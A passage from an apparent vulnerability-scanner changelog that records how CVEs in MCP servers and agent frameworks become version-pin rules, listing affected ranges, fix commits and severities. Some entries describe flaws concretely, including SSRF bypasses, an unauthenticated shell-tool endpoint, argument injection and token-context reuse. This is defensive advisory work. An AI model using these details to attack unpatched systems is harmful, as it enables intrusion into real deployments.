a version, and this is a row in `container_image_pins.py`. The fix, 17df4653 ("add
optional bearer token authentication for HTTP transport"), is in v1.2.1 and not v1.2.0,
and it is optional: `MCP_AUTH_TOKEN` unset, a 1.2.1 endpoint is still open, which the rule
cannot see and its limitations say. Docker Hub carries 1.2.0, 1.2.1, the floating `1`,
`1.2` and `latest` (all the 1.2.1 digest on 2026-10-24), `main` and `0.0.0-test`. MEDIUM,
from GitHub's CVSS 3.1 5.9.

**mcp-from-openapi (CVE-2026-115750, CVE-2026-115751) gets
`AAK-MCP-FROMOPENAPI-CVE-2026-115750-001`: `mcp-from-openapi` from 2.2.0 below 2.9.0.**
NVD, CVE-2026-115750: "mcp-from-openapi from 2.5.0 before 2.9.0 contains a credential
exposure vulnerability that allows attackers to capture Authorization and Cookie headers
because safeFetch() forwards them on cross-origin redirects." NVD, CVE-2026-115751: "from
2.2.0 before 2.9.0 contains a server-side request forgery vulnerability that allows
attackers to bypass the ssrf.blockedHosts denylist using trailing-dot hostnames."
GHSA-ff5q-5r4v-fw4v gives `<= 2.8.0`, patched in 2.9.0. Checked in the npm tarballs:
`blockedHosts` first ships in 2.2.0 (absent in 2.1.0), `safeFetch` in 2.5.0 (absent in
2.4.0), and `normalizeHostname` in 2.9.0 (absent in 2.8.0; 47fb7a65, "keep spec
credentials on their origin and normalize host lists"). The existing rule,
`AAK-MCP-FROMOPENAPI-CVE-2026-59973-001`, is HIGH for an external-`$ref` SSRF fixed in
2.5.0, so raising its floor would report 2.5.0 to 2.8.x as that SSRF: this is its own rule,
LOW from VulnCheck's CVSS 3.1 3.7, NVD's Primary metric for both. `latest` is 2.9.1, fixed,
and PyPI's `mcp-from-openapi` (0.1.0) is another project.

**langgraph-checkpoint (CVE-2026-115883) raises the floors of
`AAK-MCP-LANGGRAPH-CHECKPOINT-CVE-2026-71433-001`: postgres from 3.1.1 to 3.1.3, sqlite from
3.1.1 to 3.1.2.** NVD: "Prior to langgraph-checkpoint-postgres 3.1.3 and
langgraph-checkpoint-sqlite 3.1.2, PostgresStore, AsyncPostgresStore, SqliteStore, and
AsyncSqliteStore flatten namespace labels with \".\".join(namespace), while BaseStore
validates labels only for put and aput." GHSA-6hmw-9432-67qq gives `< 3.1.3` and `< 3.1.2`.
Checked in the sdists: postgres 3.1.2 and sqlite 3.1.1 never call `validate_op_namespace`,
and postgres 3.1.3 and sqlite 3.1.2 do (bfcfea55). It is the same flaw class as
CVE-2026-71433 at the same severity, MEDIUM, from GitHub's 6.0 (4.0), so this one is a
floor bump: the rule's one row splits into a row per package, since they are fixed at
different releases, and a file declaring both below their floors now gets a finding for
each.

**LangGraph CLI (CVE-2026-115885) gets `AAK-MCP-LANGGRAPH-CLI-CVE-2026-115885-001`:
`langgraph-cli` from 0.4.15 below 0.4.32.** NVD: "From 0.4.15 until 0.4.32, langgraph deploy
--verbose passes a temporary registry push token on standard input to docker login
--password-stdin, but the CLI subprocess helper prints command input in verbose mode."
GHSA-8prr-f582-jqq3 gives `>= 0.4.15, <= 0.4.31`, patched in 0.4.32. Checked in the
sdists: 0.4.14 has no `--password-stdin`; 0.4.15 adds it; 0.4.31 runs that `docker login`
with `verbose=verbose`, and `subp_exec` prints a command's input when verbose; 0.4.32 runs
it with `verbose=False`. A deploy CLI is in scope here for the reason every pin is: it is
a dependency a project declares, and the scanner reads the version it declares. MEDIUM,
from GitHub's 4.1 (4.0). `latest` is 0.4.38, fixed, so a stated version is required. npm's
LangGraph CLI is the scoped `@langchain/langgraph-cli`, another package.

**AWS MCP Server (CVE-2026-115845, #1090) is out of scope.** NVD: "AWS fixed this issue
service-side. No customer action is required." The AWS bulletin, 2026-149-AWS, gives
"Impacted versions: N/A (managed service, exclusively hosted)": there is no package,
image or version in a project file to read.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-58497 | 8.6 (4.0) | `@zenalexa/unicli` (npm) | **New pin** `AAK-MCP-UNICLI-CVE-2026-58497-001` (HIGH): 0.208.0 up to 0.225.2; a stated version required. | #1083 |
| CVE-2026-115477 | 7.1 (4.0) | `obsidian-tc` (npm, GHCR) | **New pin** `AAK-MCP-OBSIDIANTC-CVE-2026-115477-001` (HIGH): 1.0.1 up to 1.31.4, this CVE from 1.13.0; a stated version required. | #1084 |
| CVE-2026-115478 | 7.1 (4.0) | `obsidian-tc` (npm, GHCR) | The same new pin, from 1.0.1. | #1085 |
| CVE-2026-57207 | 5.9 | `netboxlabs/netbox-mcp-server` (Docker Hub) | **New image pin** `AAK-MCP-NETBOX-CVE-2026-57207-001` (MEDIUM): tags below 1.2.1. | #1086 |
| CVE-2026-115750 | 3.7 | `mcp-from-openapi` (npm) | **New pin** `AAK-MCP-FROMOPENAPI-CVE-2026-115750-001` (LOW): 2.2.0 up to 2.9.0, this CVE from 2.5.0; a stated version required. | #1087 |
| CVE-2026-115751 | 3.7 | `mcp-from-openapi` (npm) | The same new pin, from 2.2.0. | #1089 |
| CVE-2026-115883 | 6.0 (4.0) | `langgraph-checkpoint-postgres`, `langgraph-checkpoint-sqlite` (PyPI) | **Floors raised** on `AAK-MCP-LANGGRAPH-CHECKPOINT-CVE-2026-71433-001`: postgres 3.1.1 to 3.1.3, sqlite 3.1.1 to 3.1.2. | #1091 |
| CVE-2026-115885 | 4.1 (4.0) | `langgraph-cli` (PyPI) | **New pin** `AAK-MCP-LANGGRAPH-CLI-CVE-2026-115885-001` (MEDIUM): 0.4.15 up to 0.4.32; a stated version required. | #1092 |

CVSS is the record's CVSS 3.1 score where it has one, and its CVSS 4.0 score, marked
`(4.0)`, where that is the only metric.

Dispositioned at 2026-10-24T11:06:45Z.

## 2026-10-23 (v0.6.26): one disclosure, one new pin

The watcher opened one `cve-response` issue, #1081, at 21:35Z on 2026-10-22; it was
deferred to 2026-10-24 the same night with the ranges below, and gets a new pin, measured
with the scanner on a firing fixture and a negative one. Its CVSS 3.1 9.9
(AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) is GitHub's metric, the only score on the record, and
matches the `sev/critical` title the watcher filed; NVD lists the record as Received. NVD
text below is quoted from the API record, read on 2026-10-23 at 17:41Z.

**LiteLLM (CVE-2026-114612) gets `AAK-MCP-LITELLM-CVE-2026-114612-001`: `litellm` from
1.87.0 below 1.100.4, and 1.101.0 to 1.101.2, 1.102.0 to 1.102.1 and 1.103.0.** NVD: "From
1.87.0 until 1.100.4, 1.101.3, 1.102.2, 1.103.1, and 1.104.0-rc.2, the proxy reuses one
cryptographic context for at-rest secrets and session tokens" and "Versions 1.87.0 through
1.90.x require EXPERIMENTAL_UI_LOGIN to be enabled, while versions after 1.91.0 are
exploitable in the default configuration." GHSA-7hp6-4w63-5g45 (2026-09-30) names PyPI's
`litellm` with five package ranges, `>= 1.91.0, < 1.100.4`, `>= 1.101.0, < 1.101.3`,
`>= 1.102.0, < 1.102.2`, `>= 1.103.0, < 1.103.1` and `>= 1.104.0rc1, < 1.104.0rc2`; its
text explains why the first starts at 1.91.0: 1.87.0 through 1.90.x are exploitable "only
if `EXPERIMENTAL_UI_LOGIN=true` was explicitly set". Every range was checked before the pin
was written, in the source at 43 release tags and on main, and in eight PyPI sdists. The flaw needs two
halves. The session-token half predates the range: 1.86.7 already seals UI and CLI session
tokens with `encrypt_value_helper`, the at-rest secrets helper. The oracle half is #27141
(3b2ce201, "encrypt callback_vars in key/team metadata at rest"), which has the key API seal
a key's `callback_vars` with the same helper; it is in v1.87.0 and not in v1.86.7, and the
1.86.7 sdist seals no `callback_vars`, so 1.87.0 is the floor. The bearer path that opens
such a token runs only with `EXPERIMENTAL_UI_LOGIN` turned on through 1.90.7, and from
1.91.0 unless the variable is false (`get_secret_bool("EXPERIMENTAL_UI_LOGIN") is not
False` in `user_api_key_auth.py`), the default the advisory describes. The fix,
"bind UI/CLI session tokens to their own AES-GCM context", seals session tokens through
`encrypt_bearer_token` under a `litellm_login_` prefix that is also the AES-GCM associated
data, so a sealed secret no longer opens as a session. At the tags it is in 1.100.4,
1.101.3, 1.102.2, 1.103.1 and 1.104.0rc2, in every later release on those lines, in 1.104.0
to 1.104.5 and in every 1.105 and 1.106 release, and absent from 1.100.3, 1.101.2,
1.102.1, 1.103.0, 1.104.0rc1 and both 1.104.0 dev releases; the sdists of 1.100.3,
1.100.4, 1.104.0rc1 and 1.104.0rc2 agree. One of NVD's five commit links,
f7cd90f9, resolves to no commit in BerriAI/litellm; 1.100.4 carries the fix in its code all
the same. The pin is CRITICAL, from the record's 9.9, starts at 1.87.0, and takes the
1.101 to 1.103 lines as `also` ranges, since they sort above the 1.100.4 floor. AAK reads a
pre-release as its release, so 1.104.0rc1 and the 1.104.0 dev releases read as 1.104.0,
which is fixed, and are not reported; 1.101.0rc1, 1.102.0rc1 and 1.103.0rc1 read as their
affected releases and are. It requires a stated version, since `latest` was 1.106.2 on
2026-10-23, and reads PyPI only: npm's `litellm` is zya/litellmjs, a JavaScript port on its
own 0.x line. It reads the version, not `EXPERIMENTAL_UI_LOGIN`, so 1.87.0 to 1.90.x are
reported whether or not the flag is on, and the rule's limitations say so. The older
LiteLLM row, `AAK-MCP-LITELLM-CVE-2026-59822-001`, keeps its 1.84.0 floor, which sits
below this range, so 1.87.0 and later fire this rule alone.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-114612 | 9.9 | `litellm` (PyPI) | **New pin** `AAK-MCP-LITELLM-CVE-2026-114612-001` (CRITICAL): 1.87.0 up to 1.100.4, plus 1.101.0 to 1.101.2, 1.102.0 to 1.102.1 and 1.103.0; a stated version required. | #1081 |

CVSS is GitHub's CVSS 3.1 score, the only metric on the record.

Dispositioned at 2026-10-23T17:42:03Z.

## 2026-10-22 (v0.6.25): one disclosure, one new pin

The watcher opened one `cve-response` issue, #1071, at 21:42Z on 2026-10-21. It gets a new
pin, measured with the scanner on a firing fixture and a negative one. Its CVSS 3.1 7.5
(AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) is GitHub's metric, the only score on the record, and
matches the `sev/high` title the watcher filed; NVD lists the record as Deferred, so no score
of NVD's own is coming. NVD text below is quoted from the API record, read on 2026-10-22 at
18:10Z.

**D365 F&O MCP Server (CVE-2026-114123) gets `AAK-MCP-D365FO-CVE-2026-114123-001`:
`d365fo-mcp` below 1.11.0.** NVD: "Prior to version 1.11.0, the officially documented Azure
one-click deployment uses infrastructure/azuredeploy.json and infrastructure/main.bicep to
default the apiKey parameter to an empty string and pass it to the App Service API_KEY
setting. With API_KEY unset or empty, src/middleware/apiKeyAuth.ts passes requests through
without authentication, while src/index.ts binds the HTTP listener to 0.0.0.0 by default."
and "This issue is fixed in version 1.11.0." The flaw sits in a deployment default as much
as in the package, and the scanner can see only one of the two: the version a project
declares. It reads neither template nor the App Service's `API_KEY` setting, nor whether
Easy Auth, a Private Endpoint or an authenticating proxy sits in front of the listener, so
a 1.10.1 behind Easy Auth is reported and a 1.11.0 started with `ALLOW_UNAUTHENTICATED=true`
is not; the rule's limitations say so. The repository advisory, GHSA-8764-fh3m-wf7g
(2026-08-12), names the npm package, `d365fo-mcp`, not the repository's name, with the range
`<= 1.10.1` and 1.11.0 patched; the global advisory database answers 404 for the id on
2026-10-22, so the CVE surfaced on NVD sixty-nine days after the fix shipped. The fix is two
commits, e70bd051 ("require API_KEY instead of defaulting to no auth") and 384394a8 ("gate
the startup guard on the bind address, not NODE_ENV"), both in v1.11.0 (2026-08-13) and
neither in v1.10.1 (2026-08-11). Checked in the npm tarballs: 1.0.0 (2026-07-21), the first
release, already has the HTTP mode, mounts `apiKeyAuth` and binds `HOST || '0.0.0.0'`, and
its `dist/middleware/apiKeyAuth.js` calls `next()` when no key is configured; 1.10.1 is the
same; 1.11.0 adds `authIsConfigured`, `resolveBindHost` (loopback unless a key or
`ALLOW_UNAUTHENTICATED=true` is set, or `HOST` is explicit) and `authStartupError`, and its
`dist/index.js` exits 1 on that error before anything binds. The tarball does not ship the
templates; in the repository e70bd051 turns azuredeploy.json's `"defaultValue": ""` for
`apiKey` into `"minLength": 32` and main.bicep's `param apiKey string = ''` into a required
`@minLength(32)` parameter. HIGH, from GitHub's 7.5. `latest` is 1.21.0 (2026-10-15), fixed,
so a stated version is required: an unversioned `npx d365fo-mcp`, a global install run by
its bare name and a config that points at a deployed App Service by URL are not reported.
PyPI has no `d365fo-mcp` or `d365fo-mcp-server`, npm has no `d365fo-mcp-server`, and
`@zhound/d365fo-mcp-server` (zhound420/D365FO-claude-connector),
`@d365portal/d365fo-context-mcp` and `@iflow-mcp/dynamics365ninja-d365fo-mcp-server` (a
2026-02-26 republication on its own 1.0.x line) are other names and are not matched.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-114123 | 7.5 | `d365fo-mcp` (npm) | **New pin** `AAK-MCP-D365FO-CVE-2026-114123-001` (HIGH): below 1.11.0, a stated version required. | #1071 |

CVSS is GitHub's CVSS 3.1 score, the only metric on the record.

Dispositioned at 2026-10-22T18:10:53Z.

## 2026-10-21 (v0.6.24): two disclosures, two new pins

The watcher opened two `cve-response` issues on 2026-10-20, #1059 at 11:36Z and #1065 at
21:37Z. Both get a new pin, each measured with the scanner on a firing fixture and a
negative one. #1065's CVSS 3.1 8.6 is GitHub's metric, the only score on the record, and
matches the `sev/high` title the watcher filed. #1059's 5.3 is VulDB's CVSS 3.1 metric,
the record's only 3.1 score; its 4.0 metric says 1.9, and `pick_cvss` takes 3.1 first, so
the title and `sev/medium` label stand. NVD lists both records as Deferred, so no score of
NVD's own is coming. NVD text below is quoted from the API record, read on 2026-10-21 at
10:16Z.

**MCP TypeScript SDK (CVE-2026-111767) gets `AAK-MCP-TSSDK-CVE-2026-111767-001`:
`@modelcontextprotocol/sdk` from 1.24.0 up to 1.32.0.** NVD: "From version 1.24.0 to
before version 1.32.0, the experimental tasks feature (taskStore) did not check which
session created a task. Clients sharing one InMemoryTaskStore could list, read and cancel
each other's tasks. This issue has been patched in version 1.32.0." GHSA-22jm-h49p-29qw
(2026-10-02) names the npm package and the same range, says only a server that passes
`taskStore` to `McpServer` or `Server` is exposed, and that the 2.x packages are not
affected. The fix is 727075b5 (typescript-sdk#2925), in 1.32.0 (2026-10-02), eighteen days
before NVD published. Checked in the tarballs: 1.23.1 (2025-12-04, published after 1.24.0)
ships no task store; 1.24.0 and 1.31.0 give every `InMemoryTaskStore` method a
`_sessionId` it never reads; 1.32.0 records the session on `createTask`, answers another
session's `getTask`, `getTaskResult`, `updateTaskStatus` and `storeTaskResult` as a task
not found, pages `listTasks` per session, and checks a request's related task against its
session before queueing anything for it. The existing SDK pin,
`AAK-MCP-TSSDK-CVE-2026-104850-001`, has a 1.31.0 floor, and 1.31.0 is fixed for that
OAuth bug and affected by this one, so raising its floor would report 1.31.0 as the OAuth
bug; this CVE gets its own rule, as CVE-2026-59951 did beside the Python SDK's HIGH pin.
The pin is HIGH, from NVD's 8.6, starts at 1.24.0, where the task store first ships, and
requires a stated version: `latest` was 1.32.1 on 2026-10-21, fixed. npm has no 1.30.x or
1.31.x release after 1.32.0, so no backport line is missed. It reads the version, not
whether a server passes `taskStore`, and the limitations say so; the advisory's own test,
`grep -ri taskstore` outside node_modules, tells the two apart. On 1.30.1 both SDK rules
fire; on 1.31.0 only this one.

**mcp-ripgrep (CVE-2026-113378) gets `AAK-MCP-RIPGREP-CVE-2026-113378-001`, every
version.** NVD: "A security flaw has been discovered in mcollina mcp-ripgrep up to 0.4.0.
Affected is an unknown function of the file src/index.ts of the component Advanced Search
Tool. The manipulation of the argument fileType results in os command injection. The
attack requires a local approach." The record also carries VulDB's note that "the real
existence of this vulnerability is still doubted at the moment" and the maintainer's
answer, that the README warns the server runs shell commands. The published code decides
it. Checked in the npm tarballs: `exec` splits the command string on spaces and runs it
with `spawn(program, args, {shell: true})`; every pattern, path and glob goes through
`escapeShellArg`; and the `advanced-search` and `list-files` tools append `-t ${fileType}`
as given. 0.1.0 (2025-03-08), the first release, and 0.4.0 (2025-04-29), the newest, both
have it in dist/index.js. Escaping every sibling argument and not this one is an oversight,
not a design, and a README warning is not a fix. Nothing has been pushed since the 0.4.0
commit, no issue or pull request names `fileType`, there is no fixed release, and PyPI
has no `mcp-ripgrep`, so the pin is presence-only on npm, like
`@0xshariq/github-mcp-server`: a dependency, a lockfile entry, an `npx` launch and a
config that runs a global install by its bare name are all reported, a `uvx` launch and a
checkout started as `node dist/index.js` are not. MEDIUM, from NVD's CVSS 3.1 5.3: VulDB
scores the attacker as local with low privileges, which is where the model the server
hands its tools to stands. npm's `ripgrep-mcp` (shk1447, 2026-04-20) is another server and
the negative fixture, with the `@vscode/ripgrep` and `ripgrep` wrappers.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-111767 | 8.6 | `@modelcontextprotocol/sdk` (npm) | **New pin** `AAK-MCP-TSSDK-CVE-2026-111767-001` (HIGH): 1.24.0 up to 1.32.0, a stated version required. | #1065 |
| CVE-2026-113378 | 5.3 | `mcp-ripgrep` (npm) | **New pin** `AAK-MCP-RIPGREP-CVE-2026-113378-001` (MEDIUM): every version. No fixed release. | #1059 |

CVSS is NVD's CVSS 3.1 score: GitHub's metric for CVE-2026-111767, VulDB's for
CVE-2026-113378.

Dispositioned at 2026-10-21T10:38:04Z.

## 2026-10-20 (v0.6.23): two disclosures, one more CVE and an image on the ContextForge rule, one new presence-only pin

The watcher opened two `cve-response` issues at 04:51Z on 2026-10-20 (#1054, #1055). One
joins an existing rule, which now also reads the product's image, and one gets a new rule,
each measured on firing fixtures and negative ones. #1054 was filed `sev/unknown`: NVD and
the CVE record carry no score, but IBM's bulletin gives CVSS 3.1 6.4, MEDIUM, so the issue
takes that title and `sev/medium` when it closes. The bulletin's vector,
AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N, computes to 5.4; 6.4 is the same vector with a changed
scope. Both are MEDIUM, and the ledger records the bulletin's 6.4. #1055's CVSS 3.1 9.8,
VulnCheck's Primary metric, matches the title and label the watcher filed. NVD text below
is quoted from the API record, read on 2026-10-20 at 05:11Z and again at 05:41Z, unchanged.

**IBM ContextForge MCP Gateway (CVE-2026-8355) joins
`AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`, and the rule now reads the gateway's image.**
NVD: "The vulnerability occurs during OAuth-enabled gateway registration when the system
fails to validate the oauth_config.token_url parameter." A user allowed to create gateways
names a token URL, the gateway posts its client credentials there, and up to 256 characters
of a reply that is not a token come back in the 502. IBM's bulletin (node 7285723, first
published 2026-08-31) scopes it to 0.1.0 through 1.0.5 and names v1.0.6 as the fix; the
project's repository has no advisory for it. Checked in the source: 1.0.0 checks nothing;
from 1.0.1 `token_url` is checked with `validate_core_url` at the schema and at runtime,
but token requests still follow redirects, so a public token URL can redirect to an
internal address, and `redirect_uri` and `jwks_uri` go unchecked. The fix, dc429d91
("fix(security): validate all oauth_config URLs to prevent SSRF during gateway
registration", #5601, 2026-07-13), is in v1.0.6 and not v1.0.5: it stops following
redirects on token requests and checks both fields. 1.0.6 is below the rule's 1.0.9 floor,
so every affected release already fires, as CVE-2026-53709 (#983) and CVE-2026-53711 did,
and the pin table's row does not change. PyPI `mcp-contextforge-gateway` carries every
release from 0.1.0 to 1.0.11, and a `1.0.7.post20260921` patch on the 1.0.7 support line.

The README and the Helm chart (`charts/mcp-stack`) run `ghcr.io/ibm/mcp-context-forge`,
which no reader covered: the chart's values pinned to v1.0.5 scanned clean, for this CVE
and the rule's eight others. The release workflow tags each release (`v1.0.5`; the 0.x
releases also without the `v`) and `latest`, and the image labels name the release commit
(v1.0.5 is af178ee1, v1.0.6 d24df05e). So the rule gets an image row below 1.0.9 that reads
version tags only: on 2026-10-20 `latest` was the v1.0.11 digest, fixed, and the chart's
default `tag: latest` names no release. The 1.0.0 betas and release candidates read as
1.0.0, and `v1.0.7-20260921` as 1.0.7, as its PyPI twin does. The chart runs the image
twice, for the gateway and for its migration job, and the Helm reader reported the
migration block, because its walk starts from the end of the document. A file is now
reported on its first image block. Upgrade to 1.0.9 or later, which closes the rule's
other CVEs as well. Until then IBM's advice for this one is to take `gateways.create` away
from untrusted roles and block the gateway's egress to metadata and private ranges.

**Langchain-Chatchat (CVE-2026-75128) gets `AAK-CHATCHAT-CVE-2026-75128-001`,
CRITICAL, on every release and every image tag.** NVD: "Langchain-Chatchat through 0.3.1.3
exposes a POST /tools/call API endpoint that invokes any registered tool by name without
authentication, leaving the always-registered shell tool callable." VulnCheck's record
names PyPI `langchain-chatchat` through 0.3.1.3 and cites `tool_routes.py` at v0.3.1.
Checked in the wheels: the oldest, 0.3.0 (2024-05-06), and the newest, 0.3.1.3
(2024-07-23), both mount `POST /tools/call` and register the `shell` tool with
`@regist_tool`. `get_tool` returns from that registry unfiltered, so no setting takes the
tool away from the route, and 0.3.1.3 binds the API to 0.0.0.0:7861 by default. No release
has followed 0.3.1.3: `master` still declares `__version__ = "0.3.1.3"` and serves the route
with only a logging change. So the PyPI row is presence-only, and an unpinned reference is
reported too. PyPI's `chatchat` is another project, and Chatchat publishes no release
binaries: its GitHub releases carry no assets. The compose file runs
`chatimage/chatchat:<version>-<commit>-<date>`, built from `master` by the docker workflow,
running as root, and mirrored at `ccr.ccs.tencentyun.com/langchain-chatchat/chatchat`.
Docker Hub carries 49 tags, 0.3.0-0622 to 0.3.1.3-717e03e-20241109 and a
0.3.2-dev-d15fcd4-20241014 build, and the Tencent mirror 31 of them. Neither has a
`latest`, and 717e03e, the newest image's commit, has the route, so both get rows that
report every tag: a tag reads as its first three numbers, the dev build as 0.3.2, so the
floor is 0.3.3. Before this change Chatchat's own compose file and a requirements file on
0.3.1.3 scanned clean.

Chatchat's three path-traversal CVEs (#894-#896, 2026-10-03) were left out of scope: they
were an upload handler with no agent surface, which is a different kind of claim. This one
is the agent's tool-call layer: one unauthenticated request runs a command on a default
network bind, in code every user runs, unlike Context7's flaw in a hosted service (#618).
AAK already covers Chatchat's agent surface: `AAK-STDIO-001` cites its STDIO command
injection (CVE-2026-30617). No published Chatchat artifact has MCP code, which reached
`master` in 2025 and was never released, so the rule is `AAK-CHATCHAT-...`, not
`AAK-MCP-...`, and carries no MCP Top 10 id: ASI03 for the unauthenticated tool invocation,
with ASI04 and ASI05. No fix exists: every published release, 0.3.0 to 0.3.1.3, and every
image tag is affected, and `master` is unreleased, so there is nothing to upgrade to. Keep
port 7861 off networks you do not trust, put authentication in front of the API, and
remove the shell tool's registration: `from .shell import shell` in
`chatchat/server/agent/tools_factory/__init__.py` is the only line that registers it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-8355 | 6.4 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`: fixed in 1.0.6, below its 1.0.9 floor. The rule now reads the image too, below 1.0.9. | #1054 |
| CVE-2026-75128 | 9.8 | `langchain-chatchat` (PyPI), `chatimage/chatchat` and its Tencent mirror (images) | **New pin** `AAK-CHATCHAT-CVE-2026-75128-001` (CRITICAL): every release and every image tag. No fixed release. | #1055 |

CVSS is NVD's CVSS 3.1 score, or, for CVE-2026-8355, which NVD has not scored, the score in
IBM's bulletin.

Dispositioned at 2026-10-20T06:12:31Z.

## 2026-10-19 (v0.6.23): three disclosures, one new image pin, two out of scope

The watcher opened two `cve-response` issues at 04:40Z on 2026-10-19 (#1047, #1048),
both `sev/critical`, and a third at 13:16Z (#1049), `sev/unknown`. One gets a container
image pin, measured with the scanner on a firing fixture and a negative one. Two are out
of scope: Google's Agent Mesh, whose images that carried the affected releases are gone
from the registry. NVD carries Google's CVSS 4.0 score of 9.3 on both Agent Mesh records,
which matches the titles and `sev/` labels the watcher filed. The Apache Answer record has
no CVSS score anywhere: NVD has none, the CVE record carries only the ASF's textual
rating, moderate, and the ASF's announcement says the same. So its title and
`sev/unknown` label stay as filed, as ZCode's did (#1018). NVD text below is quoted from
the API record, read on 2026-10-19 at 14:41Z and again at 15:15Z, unchanged.

**Google's Agent Mesh (CVE-2026-102503, CVE-2026-103091) is out of scope.** NVD for
CVE-2026-102503, in 0.1.0-alpha.1 and alpha.2: "the parallel /libp2p-http ingress routes
requests directly to backend service handlers without verifying a Biscuit token or mesh
enrollment." For CVE-2026-103091, in 0.1.0-alpha.1 to alpha.8, `POST /register` enrolled
any valid OIDC token holder, and "the default policy binds sam:system:authenticated to
wildcard services and targets." The CVE records' titles name the same two flaws, and each
cites an advisory in the project's repository, GHSA-r6hp-67wp-c7jx (2026-09-04) and
GHSA-cgmg-9xf6-rrgw (2026-09-06); neither is in the GitHub Advisory Database. The first
fix is 433bc99d ("Fix security gap in HTTP Datapath ingress and proxy token leak",
2026-07-01), first in v0.1.0-alpha.3 (2026-08-06). The second is three commits marked as
part of GHSA-cgmg-9xf6-rrgw, first in v0.1.0-alpha.9 (2026-09-07): 7426c588 makes the
shipped default policy fail closed, 95685207 requires an explicit policy binding to
enrol, and aa84f0ba keys bans on the OIDC identity, so a regenerated keypair no longer
gets past one.

The project was called SAM until October, when google/sam became google/agentmesh and
its Go module `github.com/google/sam` became `github.com/google/agentmesh` (1e54eb5f,
after v0.1.0-rc.9). It ships as release binaries and as container images, and AAK reads
neither a `go.mod` nor a binary. The images are where a deployment would state its
release. The deploy workflow pushed `ghcr.io/google/sam-hub` and `ghcr.io/google/sam-node`
for alpha.1 and alpha.2, and `sam-control-plane`, `sam-router`, `sam-node`,
`sam-console`, `sam-box` and `sam-nano-init` from alpha.3, each tagged `v0.1.0-alpha.N`;
the alpha.8 run's log shows `ghcr.io/google/sam-node:v0.1.0-alpha.8` pushed. All of those
images are gone from GHCR: GitHub's packages API answers 404 for each of the seven names,
where it answers the `agentmesh-*` images with a scope error, and the registry refuses an
anonymous pull, as it does for a name that never existed. The
`ghcr.io/google/agentmesh-*` images that replaced them carry v0.1.0-rc.10, v0.1.0 and
v0.1.1, all fixed, and a `latest` that follows `main`, fixed too; their oldest commit tag
is from 2026-10-09. Every SAM release tag was a 0.1.0 prerelease besides, which the
image reader reads as 0.1.0, so no floor could tell alpha.2 from alpha.9. Nothing else
states a version. SAM's MCP client config is a URL (`http://localhost:8080/mcp`, or
`mcp-remote` on its SSE endpoint), the Helm chart at alpha.8 deploys locally built images
tagged `local`, and its Kubernetes guide used `:latest`. The SDKs, `@agentmesh-p2p/sdk` on
npm and `agentmesh-p2p` on PyPI, were first published on 2026-10-15 at 0.1.0-rc.10, after
both fixes, beside an npm `0.0.0-stage` placeholder. Their SAM-era names, `@sam-mesh/sdk`
and `sam-mesh`, were never published, PyPI's `sam-mcp` is a SAM.gov server and npm's
`sam-node` a 2014 SAM API wrapper. `tests/test_cve_triage_2026_10_19.py` holds the
boundary. Upgrade to v0.1.1, the newest release.

**Apache Answer (CVE-2026-71563) gets `AAK-MCP-APACHEANSWER-CVE-2026-71563-001`, MEDIUM,
on the `apache/answer` image from 2.0.0 up to 2.0.3.** NVD, for Apache Answer through
2.0.2: "An authorization flaw in the MCP answer retrieval tool allows holders of a global
API key to access answer content associated with hidden, deleted, or pending-review
questions." The ASF names 2.0.3 as the fix and announced the CVE on oss-security on
2026-10-16. Answer is a Go server (`github.com/apache/answer`) with no npm or PyPI
artifact: npm's `answer-ui` is a Vue component library and PyPI's `answer` an unrelated
0.1. Its README runs `docker run ... apache/answer:<release>`, and Docker Hub tags every
release and release candidate, with no two-part tags. Checked in the source:
`internal/controller/mcp_controller.go` is absent at v1.7.1 and arrives in v2.0.0-RC1,
and from there through 2.0.2 `MCPAnswersHandler` lists the answers to whatever question
id it is given, checking only each answer's own status. The fix, 63a67542 ("fix:
constrain MCP content access", 2026-08-17), is in 2.0.3 (2026-10-09) and not 2.0.2: the
tool returns nothing unless the question is shown and available or closed, and the
question-detail and comment tools get the same check. 2.0.3-RC1 is the 2.0.3 commit,
6744295f, and reads as 2.0.3. On 2026-10-19 `latest` was a separate build of that commit,
labelled 2.0.3, so it is fixed, and the compose file and Helm chart in Answer's repository
use it. A fresh install turns MCP on, and the endpoint takes an API key an administrator
issues. MEDIUM follows the ASF's rating, since the record carries no CVSS score. The
pre-Apache `answerdev/answer` image was last pushed in 2023, before MCP. Adding the pin
showed a cost in the image reader: its prefilter kept only the last part of a Docker Hub
name, so `answer` alone would have sent every YAML file containing the word through the
Helm reader, 11.5 s for a 1.9 MB file. It now keeps a Docker Hub name whole. Upgrade to
2.0.3 or later, or turn MCP off in the admin settings until then.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-102503 | 9.3 (4.0) | Google Agent Mesh, formerly SAM (`github.com/google/sam`: Go module, binaries, deleted `ghcr.io/google/sam-*` images) | **Out of scope**, non-pinnable: no artifact AAK reads states the version, and the images that carried the affected tags are deleted. Affected 0.1.0-alpha.1 and alpha.2; fixed in 0.1.0-alpha.3. | #1047 |
| CVE-2026-103091 | 9.3 (4.0) | Google Agent Mesh, formerly SAM (`github.com/google/sam`: Go module, binaries, deleted `ghcr.io/google/sam-*` images) | **Out of scope**, non-pinnable, on the same basis. Affected 0.1.0-alpha.1 to alpha.8; fixed in 0.1.0-alpha.9. | #1048 |
| CVE-2026-71563 | n/a | `apache/answer` (image) | **New pin** `AAK-MCP-APACHEANSWER-CVE-2026-71563-001` (MEDIUM): from 2.0.0 up to 2.0.3. | #1049 |

CVSS is the CVSS 4.0 score that NVD's records carry from Google as the CNA, marked (4.0);
NVD has not scored them itself. The Apache Answer record has no score, and the ASF rates
it moderate.

Dispositioned at 2026-10-19T15:17:22Z.

## 2026-10-17 (v0.6.23): CVE-2026-33032 on the router it was found in

No new disclosures. Since v0.3.2 (2026-04-20) the ledger has listed CVE-2026-33032
